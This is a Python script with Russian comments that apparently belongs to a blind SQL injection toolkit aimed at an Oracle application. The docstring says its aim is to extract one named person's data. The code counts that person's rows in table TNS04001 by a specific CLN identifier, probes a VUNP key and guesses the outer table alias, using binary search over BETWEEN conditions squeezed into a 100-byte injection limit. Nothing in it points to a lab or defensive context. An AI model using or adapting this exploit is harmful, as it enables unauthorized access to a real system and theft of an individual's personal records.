"""Разведка для вытягивания данных одного человека: сколько строк по CLN и
как называется внешняя таблица в SQL приложения.

Зачем: условие инъекции помещается в 100 B вместе с якорями, а скалярный
подзапрос по TNS04001 с ключом CLN занимает 56 символов — на байтовый
поиск (ASCII(SUBSTR(...))BETWEEN a AND b) не хватает места. Если
сослаться на колонку внешней строки (`CLN=R.CLN`), выражение укорачивается
до 45 символов и диапазонный поиск помещается в лимит.
"""
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_full as pf  # noqa: E402

ALIASES = ['R', 'T', 'E', 'X', 'A', 'B', 'C', 'F', 'H', 'N', 'S', 'V', 'W',
           'RE', 'RR', 'T1', 'A1', 'r', 't', 'e', 'x', 'a', 'b', 'c',
           'REESTRFL_RN', 'reestrfl_rn']


def count_of(cond_expr, lo, hi):
    """Число строк интервалом: двоичный поиск по BETWEEN."""
    def rng(a, b):
        return pf.oracle('(SELECT COUNT(*) FROM %s)BETWEEN %d AND %d' % (cond_expr, a, b))
    if not rng(1, hi):
        return 0
    low, high = 1, hi
    while low < high:
        mid = (low + high + 1) // 2
        if rng(mid, hi):
            low = mid
        else:
            high = mid - 1
    return low


def main():
    started = time.time()
    pf.DESDEADLINE = None
    pf.DEADLINE[0] = started + 180
    open(pf.LOGPATH, 'w').close()

    # 1. Сколько строк у человека в TNS04001 по CLN.
    base = "TNS04001 WHERE CLN='4270138B022PB8'"
    n = count_of(base, 1, 64)
    pf.log('строк по CLN: %d' % n)

    # 2. Есть ли строки по VUNP (короткий ключ для выражения).
    for key in ("VUNP=100682474", "VUNP='100682474'"):
        try:
            ok = pf.oracle('EXISTS(SELECT 1 FROM TNS04001 WHERE %s)' % key)
            pf.log('  %-22s %s' % (key, 'есть' if ok else 'нет'))
        except Exception as exc:
            pf.log('  %-22s ошибка %s' % (key, exc))

    # 3. Псевдоним внешней таблицы: корреляция по CLN.
    for alias in ALIASES:
        cond = 'EXISTS(SELECT 1 FROM TNS04001 WHERE CLN=%s.CLN)' % alias
        try:
            ok = pf.oracle(cond)
            pf.log('  псевдоним %-12s %s' % (alias, 'РАБОТАЕТ' if ok else 'строк нет'))
            if ok:
                break
        except Exception as exc:
            pf.log('  псевдоним %-12s не такой (%s)' % (alias, str(exc)[:60]))
    pf.log('запросов: %d  время: %.1f s' % (pf.STATS['requests'], time.time() - started))


if __name__ == '__main__':
    main()
